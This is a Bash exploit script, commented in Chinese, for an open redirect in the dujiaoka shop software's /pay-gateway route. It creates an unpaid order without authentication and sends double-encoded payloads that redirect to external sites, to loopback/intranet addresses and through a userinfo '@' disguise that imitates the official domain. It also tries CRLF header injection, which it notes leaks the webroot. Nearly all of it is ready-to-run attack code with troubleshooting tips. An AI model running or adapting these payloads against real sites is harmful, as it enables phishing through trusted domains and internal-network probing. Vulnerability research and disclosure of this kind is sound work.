#!/usr/bin/env bash
# =============================================================================
# 独角数卡 dujiaoka /pay-gateway/{handle}/{payway}/{orderSN} 开放重定向 (Open Redirect)
#
# 原理：handle 路径段只经 urldecode() 就传给 Laravel redirect()，前置唯一校验是
#       checkOrder()（订单存在且待支付/未过期），不校验目标是否为站内相对路径。
#       payway 段在该函数里完全不校验（pays 表 is_open 过滤只发生在下一跳
#       loadGateWay 里），因此 payway 可传任意不存在的通道名。
#       框架会先对路径段解一次编码，redirectGateway 内再 urldecode() 一次
#       => handle 必须【双重 urlencode】（%25 层）。
#
# 前置条件：
#   · 目标存在任一 status=待支付 且未过期的 orderSN
#     （可零鉴权 POST /create-order 自建，不付款；或经 /search-order-by-email 等匿名读单接口取）
#   · curl -sk --noproxy '*' 直连源站，串行 >=3s；不要 -L，不要走 CDN/代理（会改写响应）
#   · 商品有库存（下单页能取到 _token / gid / payway）
#
# 用法：
#   bash dujiaoka_pay_gateway_open_redirect.sh https://<HOST>
#   bash dujiaoka_pay_gateway_open_redirect.sh https://<HOST> <ORDER_SN> [GID] [CHANNEL]
#   CHANNEL = 支付通道 handle 字符串（建单后 /bill/<sn> 页支付链接里的那一段），默认 hpjalipay
#
# 判读：
#   HTTP/2 302 + location: https://example.com          => 绝对 URL 外跳成立（主判据）
#   HTTP/2 302 + location: //example.com                => 协议相对变体成立
#   HTTP/2 302 + location: //127.0.0.1:8080             => 回环/内网未被过滤（内网跳板）
#   HTTP/2 302 + location: https://<HOST>@example.net/  => userinfo 伪装，视觉上像官方域
#   HTTP/2 302 且 payload 用不存在通道                    => payway 不校验 is_open（加码证据）
#   HTTP/2 302 + location: <HOST>/pay/<ch>/<ch>/<sn>    => 正控（站内相对路径，链路本身正常）
#   HTTP/2 500 + 511KB + Response.php:346               => CRLF 阴性（Symfony 拦头），顺带泄露 webroot
#   HTTP/2 404 / 200「订单不存在」                        => 订单已过期，或 handle 只编码了一层
# =============================================================================
set -u
H="${1:?用法: $0 https://<HOST> [ORDER_SN] [GID] [CHANNEL]}"; H="${H%/}"
SN="${2:-}"; GID="${3:-6}"; CH="${4:-hpjalipay}"
HP="${H#*//}"                                   # 纯主机名，给 @ userinfo 伪装用
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 只打印状态行与 Location，不跟跳转、不落 body
hit(){ curl -sk --noproxy '*' --path-as-is -m 20 -A "$UA" -D - -o /dev/null "$1" | grep -iE '^(HTTP/|location:)'; }

echo '--- 0) 指纹（可选）：/order-search 200 且含 search-order-by-email / search-order-by-browser'
curl -sk --noproxy '*' -A "$UA" -o os.html -w '  /order-search -> %{http_code} %{size_download}B\n' "$H/order-search"
grep -oE 'action="[^"]*search-order-by-(email|browser)[^"]*"' os.html | sort -u
sleep 3

if [ -z "$SN" ]; then
  echo '--- 1) 零鉴权自建一张 pending 单（不付款，仅作正控锚点）'
  curl -sk --noproxy '*' -A "$UA" -c ck.txt "$H/buy/$GID" -o buy.html
  echo "  买页 $(wc -c < buy.html) 字节"
  TOK=$(grep -oE 'name="_token" value="[^"]+"' buy.html | head -1 | sed 's/.*value="//;s/"//')
  PW=$(grep -oE 'name="payway"[^>]*value="[^"]+"' buy.html | head -1 | sed 's/.*value="//;s/"//')
  echo "  _token=${TOK:0:8}...  payway=$PW"
  curl -sk --noproxy '*' -A "$UA" -b ck.txt -c ck.txt -D hdr.txt -o /dev/null \
    -X POST "$H/create-order" \
    --data-urlencode "_token=$TOK" --data-urlencode "gid=$GID" \
    --data-urlencode "email=poc$(date +%s)@example.com" \
    --data-urlencode "by_amount=1" --data-urlencode "payway=$PW" --data-urlencode "aff="
  grep -i '^location:' hdr.txt | sed 's/^/  /'
  SN=$(sed -n 's#.*/bill/\([A-Za-z0-9]\{8,\}\).*#\1#p' hdr.txt | tr -d '\r' | head -1)
  echo "  orderSN=$SN"
  sleep 3
fi
[ -n "$SN" ] || { echo '!! 没有可用 orderSN：先手工建单，或等订单过期后重来'; exit 1; }

echo '--- 2) 正控：handle=站内相对路径（%252Fpay%252F<CH>），应 302 回站内 /pay/<ch>/<ch>/<sn>'
hit "$H/pay-gateway/%252Fpay%252F$CH/$CH/$SN"; sleep 3

echo '--- 3) 主判据：handle=双重编码的绝对 URL'
hit "$H/pay-gateway/https%253A%252F%252Fexample.com/$CH/$SN"; sleep 3

echo '--- 4) 变体：协议相对 //host（Location 原样回显 //example.com）'
hit "$H/pay-gateway/%252F%252Fexample.com/$CH/$SN"; sleep 3

echo '--- 5) 变体：回环/内网地址（未被过滤，可作内网探测或本地服务钓鱼跳板）'
hit "$H/pay-gateway/%252F%252F127.0.0.1%253A8080/$CH/$SN"; sleep 3

echo '--- 6) 最长杀伤：userinfo(@) 伪装 + 任意落地路径（视觉上以官方域开头）'
hit "$H/pay-gateway/https%253A%252F%252F${HP}%2540example.net%252Fpay%252Flogin/$CH/$SN"; sleep 3

echo '--- 7) 加码：payway 段传绝不存在的通道名，仍应 302 外跳（未校验 pays.is_open）'
hit "$H/pay-gateway/https%253A%252F%252Fexample.org/hpjalipay_ZZZ_NOT_EXIST/$SN"; sleep 3

echo '--- 8) 阴性对照：CRLF 头注入（预期 500，Symfony Response.php 拒绝多 header 并回显 webroot）'
hit "$H/pay-gateway/https%253A%252F%252Fexample.com%250d%250aX-Test%253A%2520pwn/$CH/$SN"; sleep 3

echo '=== done：把每段 "HTTP/2 302 + location:" 逐条留证 ==='

# ---------------------------------------------------------------------------
# 常见失败原因 / 排错
# · handle 只编码一层（%2F）→ 404 或落回站内；必须 %252F
# · 加了 -L → 看不到 302，curl 直接跟去外域（还可能被目标风控记一笔）
# · 订单已过期 / 已支付 → redirectGateway 前置 checkOrder() 直接拒绝；重新建单
# · 走了平台代理或前置 CDN → 响应被改写，Location 看不到；必须 --noproxy '*'
# · 不要 -L、不要用浏览器打开，避免真的把请求发到钓鱼落地页
# · 若 200 且 body 里出现 "Redirecting to ..." 的 meta refresh，说明也是 redirect()
#   的输出（非 CLI 下框架同时写 302 与 meta refresh），判据仍以 Location 头为准
# ---------------------------------------------------------------------------